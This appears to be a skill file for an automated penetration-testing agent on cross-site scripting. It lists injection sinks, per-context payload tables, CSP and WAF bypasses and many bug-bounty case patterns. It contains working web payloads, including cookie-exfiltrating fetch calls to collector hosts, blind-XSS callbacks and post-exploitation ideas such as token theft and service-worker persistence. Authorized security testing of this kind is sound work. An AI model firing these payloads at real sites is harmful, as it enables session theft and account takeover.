---
name: xss
description: XSS and HTML injection testing covering reflected, stored, DOM-based, and normalization-dependent vectors
---

# XSS

Cross-site scripting persists because context, parser, and framework edges are complex. Treat every user-influenced string as untrusted until it is strictly encoded for the exact sink and guarded by runtime policy (CSP/Trusted Types).

## Attack Surface

**Types**
- Reflected, stored, and DOM-based XSS across web/mobile/desktop shells
- Scriptless HTML injection and second-order render paths

**Contexts**
- HTML, attribute, URL, JS, CSS, SVG/MathML, Markdown, PDF

**Frameworks**
- React/Vue/Angular/Svelte sinks, template engines, SSR/ISR

**Defenses to Bypass**
- CSP/Trusted Types, DOMPurify, framework auto-escaping
- Decode, normalization, sanitization, and encoding order

## Injection Points

**Server Render**
- Templates (Jinja/EJS/Handlebars), SSR frameworks, email/PDF renderers

**Client Render**
- `innerHTML`/`outerHTML`/`insertAdjacentHTML`, template literals
- `dangerouslySetInnerHTML`, `v-html`, `$sce.trustAsHtml`, Svelte `{@html}`

**URL/DOM**
- `location.hash`/`search`, `document.referrer`, base href, `data-*` attributes

**Events/Handlers**
- `onerror`/`onload`/`onfocus`/`onclick` and `javascript:` URL handlers

**Cross-Context**
- postMessage payloads, WebSocket messages, local/sessionStorage, IndexedDB

**File/Metadata**
- Image/SVG/XML names and EXIF, office documents processed server/client

## Context Encoding Rules

- **HTML text**: encode `< > & " '`
- **Attribute value**: encode `" ' < > &` and ensure attribute quoted; avoid unquoted attributes
- **URL/JS URL**: encode and validate scheme (allowlist https/mailto/tel); disallow javascript/data
- **JS string**: escape quotes, backslashes, newlines; prefer `JSON.stringify`
- **CSS**: avoid injecting into style; sanitize property names/values; beware `url()` and `expression()`
- **SVG/MathML**: treat as active content; many tags execute via onload or animation events

## Key Vulnerabilities

### DOMPurify Live-Node Sanitization

Distinguish HTML-string input from live DOM objects sanitized with `IN_PLACE`. Resolve the deployed DOMPurify build and check relevant upstream advisories; a controlled observable `nodeName` is one live-node bypass mechanism. Trace same-origin foreign nodes or `adoptNode()` into this mode before selecting the bypass ([example advisory](https://github.com/cure53/DOMPurify/security/advisories/GHSA-x4vx-rjvf-j5p4)).

### Scriptless HTML Injection

Do not require JavaScript execution before you report HTML injection. Prove that the browser creates attacker-controlled markup and a concrete security effect.

Test base or form target changes, external requests, deceptive content, DOM clobbering through `id` or `name`, and dangling markup. Report XSS only when you prove a script-capable execution path. Do not dismiss HTML injection only because CSP blocks scripts.

### Unicode Normalization

Test normalization only when the target performs it. NFKC can fold fullwidth delimiters such as `＜` and `＞` into HTML syntax.

Map validation, normalization, sanitization, encoding, and parsing in order. Start with the harmless canary `＜h1 id="baz-nfkc"＞marker＜/h1＞`.

Report a bypass only when normalization creates dangerous syntax that reaches an unprotected sink. Load `semantic_confusion` when components interpret the value differently.

### Second-Order Rendering

Follow stored values into previews, administrative pages, email, exports, and hydration. Record which stage transforms and parses the value.

### DOM XSS

**Sources**
- `location.*` (hash/search), `document.referrer`, postMessage, storage, service worker messages

**Sinks**
- `innerHTML`/`outerHTML`/`insertAdjacentHTML`, `document.write`
- `setAttribute`, `setTimeout`/`setInterval` with strings
- `eval`/`Function`, `new Worker` with blob URLs

**Vulnerable Pattern**
```javascript
const q = new URLSearchParams(location.search).get('q');
results.innerHTML = `<li>${q}</li>`;
```
Exploit: `?q=<img src=x onerror=fetch('//x.tld/'+document.domain)>`

### Mutation XSS

Leverage parser repairs to morph safe-looking markup into executable code (e.g., noscript, malformed tags):
```html
<noscript><p title="</noscript><img src=x onerror=alert(1)>
<form><button formaction=javascript:alert(1)>
```

### Template Injection

Server or client templates evaluating expressions (AngularJS legacy, Handlebars helpers, lodash templates):
```
{{constructor.constructor('fetch(`//x.tld?c=`+document.cookie)')()}}
```

### CSP Bypass

(Full policy-evaluation walkthrough and gadget catalog: `csp_bypass`; scriptless alternatives: `css_injection`, `dangling_markup`.)

- Weak policies: missing nonces/hashes, wildcards, `data:` `blob:` allowed, inline events allowed
- Script gadgets: JSONP endpoints, libraries exposing function constructors
- Import maps or modulepreload lax policies
- Base tag injection to retarget relative script URLs
- Dynamic module import with allowed origins

### Trusted Types Bypass

- Custom policies returning unsanitized strings; abuse policy whitelists
- Sinks not covered by Trusted Types (CSS, URL handlers) and pivot via gadgets

## Payload Tables — per context

Pick by sink classification, not by preference. Each payload states what it
proves; `CANARY` marks where a per-test unique token goes so execution — not
reflection — is what you verify.

### HTML node (text context, tags not escaped)

| Payload | Notes |
|---|---|
| `<svg onload=alert(CANARY)>` | smallest reliable; no `<>` filtering evasion needed |
| `<img src=x onerror=alert(CANARY)>` | works where `svg` is stripped |
| `<details open ontoggle=alert(CANARY)>` | no `src` needed; survives some tag filters |
| `<iframe srcdoc="&lt;script&gt;alert(CANARY)&lt;/script&gt;">` | bypasses inner-HTML filtering of `<script>` |
| `<script>fetch('https://collab/'+document.cookie)</script>` | proof of exfil capability, use only where authorized |
| `<body onload=alert(CANARY)>` | when injection lands before `<body>` is closed |
| `<math><mtext><table><mglyph><style><!--</style><img title="--></mglyph><img src=1 onerror=alert(CANARY)>">` | mXSS — survives DOMPurify-class sanitizers via re-parsing |
| `<noscript><p title="</noscript><img src=x onerror=alert(CANARY)>">` | mXSS in noscript context |

### Attribute — quoted

| Payload | Notes |
|---|---|
| `" autofocus onfocus=alert(CANARY) x="` | fires without interaction on autofocus-able elements |
| `" onmouseover=alert(CANARY) x="` | needs a hover |
| `" onfocusin=alert(CANARY) autofocus x="` | `focusin` bubbles; reaches ancestors |
| `"><svg onload=alert(CANARY)>` | breaks out of the attribute into a node |
| `" onclick=alert(CANARY) x="` | needs a click |

### Attribute — unquoted or single-quoted

| Payload | Notes |
|---|---|
| `onmouseover=alert(CANARY) x=` | unquoted attr injection |
| `' onfocus='alert(CANARY)' autofocus x=' | single-quoted attr breakout |
| `/onerror=alert(CANARY)//` | where `/` acts as an attribute separator |

### JS string

| Payload | Notes |
|---|---|
| `"-alert(CANARY)-"` | classic arithmetic breakout |
| `";alert(CANARY)//"` | statement terminator |
| `</script><svg onload=alert(CANARY)>` | when the string is inside a `<script>` block — close the tag first |
| `\';alert(CANARY)//` | escaped-quote contexts |
| `$(alert(CANARY))` | jQuery-aware sinks that eval expressions |

### URL / scheme

| Payload | Notes |
|---|---|
| `javascript:alert(CANARY)` | href/src where the scheme is not allowlisted |
| `data:text/html,<script>alert(CANARY)</script>` | data URLs where allowed |
| `jav&#x09;ascript:alert(CANARY)` | tab entity breaks naive scheme filters |
| `javascript&colon;alert(CANARY)` | HTML entity in href — parsed at the browser layer |

### CSS

| Payload | Notes |
|---|---|
| `expression(alert(CANARY))` | legacy IE only — usually out of scope, say so |
| `</style><script>alert(CANARY)</script>` | style-block breakout, works everywhere |
| `background:url("javascript:alert(CANARY)")` | legacy |

### DOM sinks — the payload is in the source, not the reflection

| Sink | Payload |
|---|---|
| `innerHTML` / `outerHTML` | `<img src=x onerror=alert(CANARY)>` |
| `document.write` | `<svg><animate onbegin=alert(CANARY)>` |
| `eval` / `Function` | `alert(CANARY)` as the string |
| `location` / `window.open` | `javascript:alert(CANARY)` |
| `jQuery $(html)` | `<img src=x onerror=alert(CANARY)>` |
| `setTimeout(string)` | `alert(CANARY)` |

For DOM XSS the payload must survive to the sink: open the URL with
`browser_navigate`, then confirm the handler actually fired (an `alert` dialog,
or a marker the payload set: `browser_evaluate` with `() => window.__baz_CANARY`).
A reflection in the HTML source proves nothing if the sanitizer neutralised it
before the sink.

### Blind XSS (fires later, in someone else's browser)

Support tickets, contact and feedback forms, sign-up names, order notes,
`User-Agent`/`Referer` stored in admin logs, uploaded file names, invoice and
address fields: the input is rendered in a staff panel you never see. Plant a
payload that calls back to your collector:

```text
"><script src=https://<id>.oast.fun/bx.js></script>
"><img src=x onerror="new Image().src='https://<id>.oast.fun/bx?u='+encodeURIComponent(location.href)+'&t='+encodeURIComponent(document.title)">
javascript:/*--></title></style></textarea></script><svg/onload='+/"/+/onmouseover=1/+/[*/[]/+fetch(`https://<id>.oast.fun/p?u=`+encodeURIComponent(location))//'>
```

`interactsh-client -v` gives the `<id>` and logs each hit with its source IP,
path and `Referer`. Use a distinct subdomain or path per field (`name-<id>`,
`ua-<id>`) so the hit names the field. Collect only the page URL and title:
never cookies, tokens or page content from a real staff session. The URL and
title prove where it fired; that is enough to file.

### Framework notes that change the payload

| Framework | What changes |
|---|---|
| React | JSX escapes by default; look for `dangerouslySetInnerHTML`, `href={userInput}` |
| Angular | look for bypassing of the built-in sanitizer; `DomSanitizer.bypassSecurityTrust*` |
| Vue | `v-html` is the dangerous sink; attribute binding is safe |
| Svelte | `{@html ...}` is the dangerous sink |
| Markdown renderers | `javascript:` links and inline HTML pass-through vary by renderer version |

### CSP-aware payloads

When a CSP is present, payload choice follows the policy, not habit:

| CSP state | Path |
|---|---|
| `script-src 'unsafe-inline'` | everything above works |
| nonces present | steal the nonce from the page (`<script nonce=...>` in source), reuse it |
| `strict-dynamic` | inject a `<script>` that loads another script; the nonce propagates |
| `object-src 'none'` + no unsafe-inline | look for script gadgets in allowed frameworks (AngularJS templates) |
| `base-uri` unset | `<base href="https://evil/">` hijacks relative script loads |
| no `frame-ancestors` | clickjacking is a separate finding, not XSS |

AngularJS template injection where `angular` is on the page and CSP blocks
`unsafe-inline`:

```
{{constructor.constructor('alert(CANARY)')()}}
```

This is the standard CSP bypass path when the page loads AngularJS and CSP
blocks inline scripts but not eval (unsafe-eval allowed).

### Behind a WAF

A blocked payload is not a fixed bug. Confirm the block is the WAF, bisect the
token it keys on, then change tag/event/encoding shape — `exploitation/waf_bypass`
(and `dalfox --waf-evasion`). Prove the result in the browser tool.

## Framework-Specific

### React

- Primary sink: `dangerouslySetInnerHTML`
- Secondary: setting event handlers or URLs from untrusted input
- Bypass patterns: unsanitized HTML through libraries; custom renderers using innerHTML

### Vue

- Sinks: `v-html` and dynamic attribute bindings
- SSR hydration mismatches can re-interpret content

### Angular

- Legacy expression injection (pre-1.6)
- `$sce` trust APIs misused to whitelist attacker content

### Svelte

- Sinks: `{@html}` and dynamic attributes

### Markdown/Richtext

- Renderers often allow HTML passthrough; plugins may re-enable raw HTML
- Sanitize post-render; forbid inline HTML or restrict to safe whitelist

## Special Contexts

### Email

- Most clients strip scripts but allow CSS/remote content
- Use CSS/URL tricks only if relevant; avoid assuming JS execution

### PDF and Docs

- PDF engines may execute JS in annotations or links
- Test `javascript:` in links and submit actions

### File Uploads

- SVG/HTML uploads served with `text/html` or `image/svg+xml` can execute inline
- Verify content-type and `Content-Disposition: attachment`
- Mixed MIME and sniffing bypasses; ensure `X-Content-Type-Options: nosniff`

## Post-Exploitation

- Session/token exfiltration: prefer fetch/XHR over image beacons for reliability
- Real-time control: WebSocket C2 with strict command set
- Persistence: service worker registration; localStorage/script gadget re-injection
- Impact: role hijack, CSRF chaining, internal port scan via fetch, credential phishing overlays

## Testing Methodology

1. **Identify sources** - URL/query/hash/referrer, postMessage, storage, WebSocket, server JSON
2. **Trace transformations and sinks** - Record decoding, normalization, sanitization, reparsing, and the final sink
3. **Classify context** - HTML node, attribute, URL, script block, event handler, JS eval-like, CSS, SVG
4. **Assess defenses** - Output encoding, sanitizer, CSP, Trusted Types, DOMPurify config
5. **Craft payloads** - Minimal payloads per context with encoding/whitespace/casing variants
6. **Multi-channel** - Test across REST, GraphQL, WebSocket, SSE, service workers

## False Positives

- Reflected content safely encoded in the exact context
- CSP with nonces/hashes and no inline/event handlers
- Trusted Types enforced on sinks; DOMPurify in strict mode with URI allowlists
- Scriptable contexts disabled (no HTML pass-through, safe URL schemes enforced)
- The target does not perform the claimed normalization or decode
- A normalized value is safely encoded before the final sink

## Pro Tips

1. Start with context classification, not payload brute force
2. Use DOM instrumentation to log sink usage; it reveals unexpected flows
3. Keep a small, curated payload set per context and iterate with encodings
4. Validate defenses by configuration inspection and negative tests
5. Prefer impact-driven PoCs (exfiltration, CSRF chain) over alert boxes
6. Treat SVG/MathML as first-class active content; test separately
7. Re-run tests under different transports and render paths (SSR vs CSR vs hydration)
8. Test CSP/Trusted Types as features: attempt to violate policy and record the violation reports

## Real-world patterns

`search_disclosed_reports(query="<context> xss <feature>", vuln_class="xss")`, e.g. `query="stored xss markdown"`, `query="dom xss postmessage"`, `query="xss redirect parameter"`:

- GitLab #526325 — stored XSS in wiki pages; #1212822 — stored XSS in Mermaid while viewing Markdown.
- Imgur #484434 — stored XSS on profiles.
- Valve #409850 — XSS in the Steam React chat client ($7,500).
- Slack #146336 — XSS via a parameter in the location hash.
- Reddit #1962645 — redirect parameter allowing XSS on accounts.reddit.com ($5,000).
- CS Money #1010466 — blind XSS through image upload.

### From the disclosed-report library

Patterns the highest-paid public reports in this class share (query `search_disclosed_reports` for the full write-ups):

- **Renderer disagreements.** Markdown, rich-text, BBCode and diagram renderers (reference filters, `pre`/`code` language attributes, quick-action menus) select a node with one rule and build the output with another; that gap lets attributes or event handlers through. Top payouts in this class are renderer bugs, not reflected parameters.
- **`javascript:` after login.** Post-login redirect parameters (`dest`, `next`, `return_to`) that end in `location = value` fire `javascript:` once the victim authenticates.
- **Frameworks do not stop URLs.** React and similar escape text, not `href`; any user-controlled link (`[url]` tags, profile links, rich-text links set through the API) is a `javascript:` sink.
- **Legacy embedded tools.** Old Swagger UI (`?configUrl=`/`?url=`), documentation portals and status pages on company subdomains.
- **Email and document sanitizers.** HTML-email sanitizers bypassed with CSS escapes and `cid:` URLs; SVG `data:` images in rich text that execute when opened directly.
- **AI chat and previews.** Markdown image/link rendering in chat assistants and link previews.

## Proof standard (Baz)

- Browser-tool execution on the target origin: `alert(document.domain)` (or a console marker via `devtools`) — never a screenshot of the payload in the HTML alone.
- Stored: execution in a **second** account's session viewing the content; blind: your interactsh hit carrying the admin page URL and title (from the target's IP space), never staff cookies or page content.
- Show impact where possible: read a CSRF token or call an API as the victim (`exploitation/exploit_chaining`).
- State the sink and context, the payload as sent and as it reached the sink (when decoding/normalization changed it), and which defense it got past (sanitizer setting, CSP, Trusted Types). If no script ran, call it HTML injection.

## Triage reality

- Rejected: self-XSS, XSS on sandboxed/user-content domains, `alert` only in your own preview, XSS needing unrealistic interaction, payload reflected but blocked by CSP with no bypass.
- Higher: stored over reflected, admin/staff context, no interaction, chained to ATO.
## Tells from disclosed reports
- **The top-paid XSS sits in markdown and rich-text extensions:** reference filters, redaction, custom emoji, quick commands, link-style escapes, Mermaid prototype pollution, Kroki attributes (GitLab, $13–16k). Each extension is its own parser. Test them one at a time.
- **React and Vue still pass `javascript:`** in `href`/`src` (Steam chat `[url]`, $7.5k). Rich text and BBCode that map to links are the way in.
- **Sanitizer differentials:** `<iframe <><a href=javascript&colon;…>` (wordpress.com), CSS escapes plus `cid:` URLs (HEY, $5k), an entity declaration disabling the SVG whitelist (Shopify, $5k), `data:image/svg+xml` opened directly in the origin (Shopify, $5.3k).
- **Cookie-reflected XSS plus a cookie setter** (Grammarly `/cookies`, Yelp `?canary=`). Find cookies echoed into the DOM, then any way to set them.
- **Third-party gadgets:** old Swagger-UI `?configUrl=data:` (Shopify Jamf, $9.4k), Marketo or Wistia message listeners, Convertro hash parameters.
- **Blind XSS into staff views:** support-chat filenames, address fields, report names, profile names, User-Agent. Use an OOB callback payload.
- **OAuth and login `next`/`redirect_uri` accepting `javascript:`** (Uber login $3k, MoPub).
- **Self-chosen identifiers rendered raw:** user-created UUIDs or handles (Upserve), deeplink `text=` parameters (Twitter DMs).
- **Validated on create, not on edit.** Reddit checked links when a scheduled post was created, but the edit request took a `javascript:` link straight from the client ($5k). Replay every create payload through the edit, schedule, draft, duplicate and API-v2 paths.
- **Imports render what the source never allowed.** GitLab imported GitHub label colours unsanitised; the PoC was a fake GitHub API server returning `"color":"<payload>"`. Project exports let `note_html` and `cached_markdown_version` be set directly. When a feature imports from a URL or archive, serve your own source and put payloads in fields the original UI restricts.
- **Gadgets already on the page beat CSP.** HEY's Stimulus `data-controller="beacon"` auto-posted an injected `<form>` with the CSRF token added by the framework (set up mail forwarding, $5k). Look for framework attributes (`data-controller`, `data-action`, `x-data`, `ng-*`, `hx-post`) that run behaviour without inline script.
- **Unicode that normalises to `<`.** Rockstar decoded fullwidth `＜` (U+FF1C) to `<` after escaping. Try `＜script＞`, `\u003c`, overlong UTF-8 and combining characters when ASCII `<` is encoded.
- **Files served inline from the app's origin.** TikTok Ads served uploaded "MP4" and XML containing HTML; Slack's own PDF viewer rendered crafted PDFs ($4.9k). Upload HTML, SVG, XML and polyglots with an allowed extension and open the stored URL directly.
- **The tag vendor is part of the attack surface.** An IDOR in Tealium let a researcher edit `utag.js` served on Uber domains (stored XSS everywhere, $6k). List third-party script hosts and test their admin consoles for the target's account.

### Scheme and URL filters (`javascript:` sinks)

- **Scheme filters that look for the allowed host, not the scheme.** `javascript:https://allowed.com/%0Aalert(document.domain)` (an `https:` label, `//` comment, newline, then code) passes "contains our domain" checks. Starbucks went further with a leading control char and tabs inside the word: `%19Jav%09asc%09ript:...` (Starbucks #438240, #526265). Same shape: `javascript:alert(1)//https://www.evernote.com/` (Evernote #1518343), `javascript://%0aalert(1)` (Stripe, MoPub, H1 Jira preview #212721), `javascript:alert/**/(document.domain)` (pixiv #1503601).
- **Where `javascript:` hides.** Post-login `redirect_to`/`next`/`ReturnUrl`/`return_to` (WordPress.com #2055132, GitLab Jira connect #1194254, GoCD #2419227), logout `?service=`/`?home=`, OAuth error pages, Shopify `google_apps_uri`, deeplink `page=`, custom-button/link fields in app settings (Stripe #1823216, Coinbase developer URL #100829, Grafana URL in GitLab admin #684268, Swiftype document `url` #1245787, git submodule `url` in GitLab #218872, package metadata `home_page` rendered as a link in an internal PyPI mirror #126906). Any field typed "URL" that is later rendered as `<a href>` deserves one `javascript:` try.
- **Redirect fallbacks render links.** When the Location header is missing or malformed (invalid port `//x:1/:///%01javascript:...` blocks the redirect in Firefox, Rails `redirect_to` with a bad URL), the "click here" body link carries your value (Twitter dev #260744, Rails #1955370).
- **`data:` and entity forms.** `<a href="data:text/html;charset=utf-7;base64,...">` survived a filterXSS-style list (Judge.me #1398285); `data:text/html;base64,` in an `image_url`/`recipe_url` parameter (Instacart #227809); `javascript&colon;alert&lpar;1&rpar;` (polldaddy #264832) and entities without the trailing semicolon beat `wp_kses_bad_protocol` (#339483) and CodeIgniter `xss_clean` (`javascript&NewLine;&colon;` #171670). Redirect paths that accept `%0d%0adata:text/html,<svg/onload=...>` (Badoo #177624).
- **Link text that is also the attribute.** Autolinkers and markdown links build `<a href="URL">` from user text, so nested constructs break out: `[ ](https:// style=animation-name:x onanimationiteration=...)` (Rocket.Chat #735638), `[ ](http://a?p=[[/onclick=alert(0) .]])` (Phabricator #758002), `<a href="http://<a href="javascript:..">` (#798599), `gem '<img/src/onerror=alert(location)>'` double-linked in a Gemfile (GitLab #729341).

### Filter and WAF bypass shapes that worked

- **Strip-once and replace filters.** `htthttpps` loses `http` once and becomes `https` (Chaturbate #429298); `j<>avascript:` and `&<>lt;` where the backend removes `<>` after the WAF ran (Rockstar #309531); `onmou<seover=1&ale<rt(1<)` where the server strips `<` after the WAF (data.gov #265528); the nested `<</<x>script...` tag-rebuild (Twitter #341908). Test whether the server strips something after the check, then split trigger words with that character.
- **Tags the WAF has no signature for.** `<brute onbeforescriptexecute=confirm(1)>` and `<b onbeforescriptexecute=...>` (data.gov #263226, Starbucks #140616, Firefox only), `<details onauxclick=x=prompt,x`${document.cookie}`>` needing a right-click (Zomato), `<marquee onfinish=...>` (Hydra #456333), `<!-->` before the tag (Shopify #415484), `<m\bath xml:base=...>` (Rockstar). Use backtick calls (`alert`1``) when `(` is filtered.
- **Existing CSS animations as a zero-click trigger.** Reuse a keyframe the app already defines: `" style="animation-name:swoop-up" onanimationstart="alert()` (Shopify #1699762), `animation-name:gl-spinner-rotate onanimationend` (GitLab #859333), `blink` (Rocket.Chat). Without interaction and without `autofocus`.
- **Forcing a hover or click.** `style="position:fixed;top:0;left:0;border:999em solid green" onmouseover=...` makes the element fill the viewport so any mouse movement fires it (Crowdsignal #2012636); a transparent `fixed-top` link with an allowed class does the same for a click (GitLab v-safe-html #1579645); `accesskey=x onclick=...` (BuddyPress #592316, Starbucks `%2522%2520accesskey='x'%2520onclick=` #716761).
- **Encoding layers.** Double encoding `%2522` (Rockstar #246505, Starbucks); IIS `%u0022` in the query (Starbucks #227486); entity-encoded `&#34;&#62;&#60;` stored in product names that the app later decodes (Judge.me #1416672, #1428207); value HTML-escaped into a `data-*` attribute that JS reads back decoded and passes to jQuery `.after()` (Pontoon #3988961, email local part `"<script>..</script>x"@example.org`). Acronis: HTML-encoded input placed inside a JS string accepted `">`.
- **Uppercased input.** If the server uppercases the value, JSFuck-style payloads or numeric entities still run (Hotwire #1420529).
- **Many unclosed allowed tags push one more past a sanitizer.** `<p><p><p><p><p><p><p><p><audio/src/onerror=alert(1)>` in MercadoLibre messages (#1675516); `<option/><select/><img src=xx: onerror=...>` (Shopify #246794); DOMPurify-style hooks that keep `data-*` (Trix `data-trix-serialized-attributes` #3581911).
- **Parameter *names*, paths and headers get reflected too.** `?contact[email]%20onfocus%3d...%20autofocus%20a=a` (Shopify #709336); Rails tag helpers that do not validate attribute names (`data: {params[:x] => ...}` #1444151); the URL path (`/(A('onerror='alert`1`'x))/Signin.aspx` ASP.NET cookieless sessions, DoD/MTN); `Referer`, `X-Forwarded-Host`, `Who-Platform` and `User-Agent` echoed in error pages or admin logs (Semrush #297203, DoD #882220, WHO #836689, MoPub #275518). Check the 400/404/429/500 pages and their JS (`ga('set', ...)` Quora #189768).
- **Duplicate parameters and the first/second split.** H1 `/redirect` verified the signature on the first `url` but the page rendered the second (`url=JAVASCRIPT:alert%09(...)` #293689); IRCCloud joined duplicates with a comma so `hostname=x" type="text/javascript"> /*&hostname=*/alert(1);//` glued two values into a script (#150083); Starbucks fired only when `xtl_coupon_code` was sent twice (#531042).
- **JS-in-HTML breakouts.** Close the block or balance the syntax: `</script><svg onload=...>`; `' ,alert(), '` in a path reflected into JS (Reddit #1051373); `});alert(document.cookie);(test=>{{({<!--` in dota2 #292457; rebalancing braces to keep the surrounding script valid (Shopify git `installation_id` #1410459); `` alert`1` `` when parentheses are stripped (DoD #2888784); a backslash that cancels the server-added escape (Zomato #311639). Rails `j()` does not escape backticks (`` `${alert(1)}` `` #474262) and `to_json` does not escape keys (#47280).
- **Scanner-silent bugs.** data.gov was found by manually opening Google-dorked URLs because the WAF killed scanner traffic (#263226). Reflection in rarely hit paths (error templates, `/status`, search-as-you-type APIs, path suffixes) is where scanners do not look.

### Where payloads were stored and fired

- **Secondary and admin views fire what the main UI escapes.** Reddit mod-notes hover card (#1504410), Shopify order timeline (supplier, location, staff names #166887, #167075, #946053), Shopify admin order "first page they visited" built from a `_landing_page` cookie set `javascript:alert(1)` by the buyer (#214044), Slack share-post menu (#148848), GitLab approver dropdown/deploy key/branch-name merge-request widgets (#346111, #1588732, #723307), Nextcloud notifications and rename-error toast (#896522), autocomplete dropdowns everywhere. After a stored payload "does nothing", try every other screen that lists the object.
- **Entities named by an attacker-owned third party.** Facebook page names in a connect dropdown (#267570), Mastodon toot data in IRCCloud embeds (#1887917), VK/rutube/urban-dictionary titles in search answers (#181823, #910427, #1110229), a Gist title rendered on a Slack raw page (#11073), OAuth app names in TweetDeck (#119471), `utm`/referrer values saved with an order. If the feature pulls metadata from a URL or OAuth provider, run your own server.
- **Device and telemetry fields.** A machine hostname set to a payload fired in an admin inventory dashboard (Sal #995995); SMTP bounce text of your own mail server rendered via `.html()` (xvideos `5.1.1 <img src onerror=...>` #2956266); app and plugin names (Chaturbate #384814).
- **Email local parts and display names.** `"<svg/onload=alert()>"@x.com` or `<svg/onload=...>abc@test.com` for staff invites (Shopify #267177), store contact email shown on the public app page (#1107726), packing-slip `<style>` injection that rewrote quantities on a printed document (Shopify #1087122), company name in outbound email (TikTok #1022655). Mail templates and PDFs are HTML injection even when the web UI is clean.
- **Writing through the API bypasses UI sanitization.** Linkpop GraphQL `pageUpdate`, Shopify blog `body_html` via admin API, Rocket.Chat `chat.postMessage` attachments (`fields[].value` #899954), Quantopian websocket frames, Slack posts editor websocket messages (#132104), Zomato order notes via app API (#724889). Replay with Burp and remove client-side length/type checks (usernames limited to alphanumerics in the form but not in the request).
- **A string field that accepts an object.** JSON/query nesting turns a "string" into a React element: `error[props][dangerouslySetInnerHTML][__html]=...&error[_isReactElement]=true&error[type]=body` (Imgur #124277, H1 #49652). Dated for modern React (needs `$$typeof` Symbol), but try objects and arrays for any field a framework renders.
- **Filenames and upload metadata.** The file name itself (`"><img src=x onerror=...>.jpg`) fires on upload lists and error toasts (MTN #1264832, LINE #1639919, Nextcloud #662204, Imgur #583710, WordPress "file exceeds upload size" error #203515, WP attachment metadata `sub_sizes[].file` into `src` #3931771). Node/PHP directory-listing modules (serve, glance, http-file-server, ~15 reports) print unescaped filenames: `touch 'javascript:alert(1)'`.
- **Content scanners with limits.** phpBB only scanned the first 256 bytes of an SVG, so pad before the payload (#3606773); Concrete5 blocked `.html` but accepted SVG containing `<html><script>` (#437863); `.mml`/MathML or SVG sniffed by Marcel from the extension (Rails #429873); IE-era content sniffing of polyglots, no `Content-Type`, `text/html; x=y` defeating exact-match "dangerous type" checks (Twitter #84601, Fizzy #3943339, Uber #126197).
- **Open-ended content hosts.** An upload that lands in the same origin as the app (Dust conversation HTML #3115705, Nextcloud mail attachment preview #3594137) turns into API calls as the victim. The second request returning a different Content-Type (HEAD says `image/*`, GET returns HTML) beat H1's image-proxy check (#2106708).
- **Exports and downloads rendered as HTML.** Rocket.Chat HTML export (#3779690), Nextcloud admin log downloaded as an HTML file after log pollution (#146278), IntenseDebate RSS (#1664914), RDoc/README renderers on forges (GitLab RDoc/RST/Textile #200693, #205497, #205498).

### Delivery and escalation

- **Self-XSS made real.** Login CSRF + logout CSRF + WAF bypass for a review edit page (Zomato #632017, $300); CSRF to create the payload object in the victim's account (Imgur favorites folder #323005, Judge.me #1404804, TikTok reflected + CSRF password change #968082); cookie tossing + predictable CSRF token (Cloudflare Access #3423950); clickjacking an embed iframe (Imgur #892289). Self-XSS alone is routinely closed; show the chain.
- **POST reflected XSS** is delivered with an auto-submitting form; hide the URL with `history.pushState('', '', '/')` (dozens of DoD and MTN reports), or use `enctype="text/plain"` when the endpoint parses JSON (MTN #924851, Urban Dictionary #1237321).
- **Cache poisoning makes reflected XSS stored.** Cookie `hav` reflected on a `.php.js?x` path that the CDN caches (Expedia #1760213); `X-Forwarded-Host` into `data-site-root` that JS then fetches and writes (data.gov #303730); Discourse X-Forwarded-Host (#394016). Key on unkeyed headers and cacheable extensions.
- **Attribute-name and reserved-key tricks in framework helpers.** Rails `url_for` with `script_name`/`domain`/`host` from params (GitLab safe_params #946728, Fizzy `script_name` rewriting pagination to an ActiveStorage blob URL serving HTML #3943339).
- **CSP bypass by hosting the script on the same origin.** GitLab: an iframe `srcdoc` loading `/ns/proj/-/jobs/ID/artifacts/raw/alert.js` from your own CI job artifact (#977697, #1212822, #1342009, #950190), `<base href=//attacker>` plus nonce'd webpack chunks of the same file names (#1481207), `data-remote`/`data-type=script` links picked up by jQuery globalEval (#806571). Look for any feature that lets you host a file on the app's own origin (job artifacts, raw blob URLs, wiki attachments, API upload endpoints, JSONP on allowed hosts: Twitter `tpm_cb=` #153666, Quora `__e2e_action_id=`).
- **CSP bypass via Angular on an allowed host.** An allowed google.com/recaptcha path serving AngularJS: `<img src=x ng-on-error=...>` then read the nonce from an element and append your own `<script nonce=...>` (PortSwigger #2279346).
- **When CSP blocks script, steal with markup.** Reflected `flowId`/error params on accounts pages under strict CSP still paid as HTML injection (Mozilla #1880896 $1k); an OIDC `form_post` page reflecting `state` into an auto-submit form leaks the authorization code despite CSP (#2515808); CSS injection leaks CSRF tokens with attribute selectors (Chaturbate #386334, Acronis #1245165 via client-side path traversal + open redirect). Brave reader mode exposed the page title in a nonce placeholder (#1436142).
- **Impact amplifiers that persuaded triage.** A token endpoint returning the accessToken despite HttpOnly cookies (Linktree #1698652), `/account/sessions` HTML sent back to your server (SideFX #1669764), writing mail-forwarding rules, CSRF-set greeting text rendered in an AI help chat to read `__remixContext` user info (Shopify #2509022), and chaining a staff-panel XSS to code execution through a plugin editor (Uber WP Stream #127948, $5k). Say what the victim loses.

### Libraries, products and known CVE paths

- **Renderers and sanitizers to fingerprint and test by version.** Rails-html-sanitizer (`svg`/`math` + `style`, `noscript`, `select`+`style`, `<svg><use href=data:image/svg+xml;base64,...>`; CVE-2022-23517..23520, #1694173, #2931688, #2931691), DOMPurify mXSS (`<form><math><mtext></form><form><mglyph><svg>...` #1024734; GitLab `v-safe-html` allowing `data-disable-with`), Trix paste (#2819573, #2521419), jQuery < 3.5 (`<option><style></option></select><img src=x onerror=alert(1)>` #1812768), `filterXSS` allowing conditional comments `<!--[if` (Judge.me #1404804), WordPress kses, `wp_targeted_link_rel` regex reparsing attributes (#509930), Mermaid `%%{init: {'__proto__': ...}}%%` (#1280002), react-autolinker and marked parsers.
- **Prototype pollution as an XSS gadget.** Third-party embed scripts read config from `?__proto__.x=`/`#__proto__[asd]=alert(1)` (Wistia #986386, Swiftype st.js #998398).
